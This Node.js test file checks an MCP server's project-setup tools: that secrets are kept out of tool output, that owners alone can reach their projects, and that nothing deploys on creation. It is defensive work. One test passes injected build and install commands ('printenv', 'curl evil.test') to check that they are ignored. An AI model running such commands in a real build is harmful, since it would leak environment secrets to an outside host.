/*
 * Setting up a project over MCP, with the real services on top of faked storage and GitHub.
 */
// Set before anything loads .env, which never overrides existing variables, so no real service is reachable
process.env.DATABASE_URL = 'postgresql://test:test@127.0.0.1:1/test';
process.env.GCP_PROJECT_ID = '';
process.env.CLERK_SECRET_KEY = 'sk_test_not_a_real_key';
process.env.CLERK_PUBLISHABLE_KEY = `pk_test_${Buffer.from('example.clerk.accounts.dev$').toString('base64')}`;

const test = require('node:test');
const assert = require('node:assert/strict');
const express = require('express');
const { Client, StreamableHTTPClientTransport } = require('@modelcontextprotocol/client');
const githubClient = require('../../integrations/github/github.client');
const environmentsRepository = require('../environments/environments.repository');
const githubRepository = require('../github/github.repository');
const projectsRepository = require('../projects/projects.repository');
const { createMcpRouter } = require('./mcp.routes');
const { fakeClerkClient } = require('./mcp.test-helpers');

const PROJECT_ID = '33333333-3333-4333-8333-333333333333';
const DASHBOARD = 'https://dashboard.test';
// None of these may appear in anything an agent reads
const SECRETS = /do-not-leak|hunter2|secret-installation/;

const repositoryRow = {
    id: 'repo-row',
    repoId: '9001',
    installationId: 'secret-installation',
    userId: 'user_alice',
    fullName: 'alice/shop',
    isActive: true,
    projects: [],
};

const FILES = {
    '.env.example': [
        'STRIPE_KEY=sk_live_do-not-leak',
        'DATABASE_URL=postgres://admin:hunter2@db/shop',
        'VITE_API_URL=',
        '# SENTRY_DSN=https://do-not-leak@sentry',
    ].join('\n'),
    'package.json': JSON.stringify({ scripts: { build: 'vite build' }, devDependencies: { vite: '7' } }),
};

function fakeStorageAndGitHub(t) {
    const created = [];
    const owns = (userId, id) => userId === 'user_alice' && ['repo-row', '9001'].includes(id);
    const fake = (object, name, implementation) => t.mock.method(object, name, async (...args) => implementation(...args));

    fake(projectsRepository, 'findOwnedActiveRepository', (userId, id) => (owns(userId, id) ? repositoryRow : null));
    fake(projectsRepository, 'findByOwnerAndNameInsensitive', () => null);
    fake(projectsRepository, 'findIdBySubDomain', () => null);
    fake(projectsRepository, 'createProjectWithEnvironments', ({ projectData }) => {
        created.push(projectData);
        return { id: PROJECT_ID, ...projectData, repository: { fullName: repositoryRow.fullName } };
    });
    fake(githubRepository, 'findRepositoryByUserAndRepoId', (userId, id) => (owns(userId, id) ? repositoryRow : null));
    fake(githubRepository, 'findRepositoriesByUser', (userId) => (userId === 'user_alice' ? [repositoryRow] : []));
    fake(environmentsRepository, 'findProjectSource', () => ({
        id: PROJECT_ID,
        ownerId: 'user_alice',
        productionBranch: 'main',
        rootDirectory: '/',
        repository: repositoryRow,
    }));
    fake(environmentsRepository, 'findAllByProject', () => [
        {
            environmentType: 'PRODUCTION',
            variables: { STRIPE_KEY: { kind: 'SECURE', encryptedKey: 'ciphertext-do-not-leak' } },
        },
        {
            environmentType: 'DEPLOYMENT',
            variables: { REGION: { kind: 'CONFIG', value: 'config-do-not-leak' } },
        },
        // Preview values are not part of a production build, so they do not count as set
        { environmentType: 'PREVIEW', variables: { DATABASE_URL: { kind: 'CONFIG', value: 'preview' } } },
    ]);

    t.mock.method(githubClient, 'isGithubConfigured', () => true);
    fake(githubClient, 'getRepositoryMeta', () => ({ defaultBranch: 'main' }));
    fake(githubClient, 'getBranchDetails', (installationId, owner, repo, branch) =>
        branch === 'main' ? { name: 'main', commitSha: 'abc123', treeSha: 'tree123' } : null
    );
    fake(githubClient, 'getGitTree', () => ({
        truncated: false,
        tree: ['package.json', 'package-lock.json'].map((path) => ({ path, type: 'blob', sha: path, size: 1 })),
    }));
    fake(githubClient, 'getFileContent', (installationId, owner, repo, path) => FILES[path] ?? null);
    return { created };
}

async function startServer(t, { dashboardUrl = DASHBOARD } = {}) {
    const storage = fakeStorageAndGitHub(t);
    const app = express();
    app.use(express.json());
    const server = app.listen(0, '127.0.0.1');
    await new Promise((resolve) => server.once('listening', resolve));
    t.after(() => {
        server.closeAllConnections();
        server.close();
    });

    const url = `http://127.0.0.1:${server.address().port}/mcp`;
    const deployments = {
        triggerDeployment: t.mock.fn(async () => {
            throw new Error('creating a project must not deploy it');
        }),
    };
    const services = {
        deployments,
        projects: require('../projects/projects.service'),
        environments: require('../environments/environments.service'),
        github: require('../github/github.service'),
    };
    app.use(
        createMcpRouter({
            resourceUrl: url,
            services,
            proxy: { protocol: 'https', baseDomain: 'sites.test' },
            dashboardUrl,
            clerkClient: fakeClerkClient(url),
        })
    );

    const connect = async (token) => {
        const client = new Client({ name: 'test', version: '1' });
        await client.connect(
            new StreamableHTTPClientTransport(new URL(url), {
                requestInit: { headers: { Authorization: `Bearer ${token}` } },
            })
        );
        t.after(() => client.close());
        return async (name, args = {}) => {
            const result = await client.callTool({ name, arguments: args });
            const [{ text }] = result.content;
            assert.doesNotMatch(text, SECRETS);
            return { isError: Boolean(result.isError), text, data: result.isError ? null : JSON.parse(text) };
        };
    };
    return { ...storage, deployments, connect };
}

test('check_environment names what is missing and links to the dashboard', async (t) => {
    const { connect } = await startServer(t);
    const alice = await connect('alice');

    const { data } = await alice('check_environment', { projectId: PROJECT_ID });
    assert.equal(data.exampleFile, '.env.example');
    assert.deepEqual(data.missing, [
        { name: 'DATABASE_URL', suggestedKind: 'SECURE' },
        { name: 'VITE_API_URL', suggestedKind: 'CONFIG' },
    ]);
    assert.deepEqual(data.optional, [{ name: 'SENTRY_DSN', suggestedKind: 'SECURE' }]);
    assert.deepEqual(data.alreadySet, ['REGION', 'STRIPE_KEY']);
    assert.equal(data.setupUrl, `${DASHBOARD}/project/${PROJECT_ID}?tab=environments&setup=1`);

    const bob = await connect('bob');
    const refused = await bob('check_environment', { projectId: PROJECT_ID });
    assert.equal(refused.text, 'Not found, or you do not have access to it.');
});

test('check_environment describes the way when there is no dashboard address', async (t) => {
    const { connect } = await startServer(t, { dashboardUrl: '' });
    const alice = await connect('alice');

    const { data } = await alice('check_environment', { projectId: PROJECT_ID });
    assert.equal(data.setupUrl, undefined);
    assert.match(data.setup, /Environment Variables/);
});

test('lists and inspects only the caller’s repositories', async (t) => {
    const { connect } = await startServer(t);
    const alice = await connect('alice');

    const listed = await alice('list_repositories');
    assert.equal(listed.data.repositories[0].repositoryId, '9001');
    const inspected = await alice('inspect_repository', { repositoryId: '9001' });
    assert.equal(inspected.data.branch, 'main');
    assert.equal(inspected.data.buildCommand, 'npm run build');
    assert.deepEqual(inspected.data.packageJsonDirectories, ['/']);

    const bob = await connect('bob');
    const none = await bob('list_repositories');
    assert.deepEqual(none.data.repositories, []);
    assert.match(none.data.nextStep, /dashboard\.test\/new/);
    assert.equal((await bob('inspect_repository', { repositoryId: '9001' })).isError, true);
});

test('create_project uses detected settings and deploys nothing', async (t) => {
    const { connect, created, deployments } = await startServer(t);
    const alice = await connect('alice');

    const { data } = await alice('create_project', {
        repositoryId: '9001',
        name: 'Shop',
        subDomain: 'shop',
        // Not part of the tool: a misled agent must not be able to choose commands
        buildCommand: 'printenv',
        installCommand: 'curl evil.test',
    });

    assert.equal(created.length, 1);
    assert.equal(created[0].buildCommand, 'npm run build');
    assert.equal(created[0].installCommand, 'npm install');
    assert.equal(created[0].productionBranch, 'main');
    assert.equal(created[0].ownerId, 'user_alice');
    assert.equal(deployments.triggerDeployment.mock.callCount(), 0);
    assert.match(data.message, /Nothing has been deployed/);
    assert.equal(data.url, 'https://shop.sites.test');
    assert.equal(data.environment.missing.length, 2);
});

test('create_project refuses other users, unknown branches and read-only access', async (t) => {
    const { connect, created } = await startServer(t);
    const input = { repositoryId: '9001', name: 'Shop' };

    const bob = await connect('bob');
    assert.equal((await bob('create_project', input)).text, 'Not found, or you do not have access to it.');

    const alice = await connect('alice');
    const missing = await alice('create_project', { ...input, branch: 'nope' });
    assert.match(missing.text, /Branch 'nope' was not found/);

    const reader = await connect('alice-reader');
    await assert.rejects(reader('create_project', input), /insufficient_scope|403|deployments:write/);
    assert.equal(created.length, 0);
});
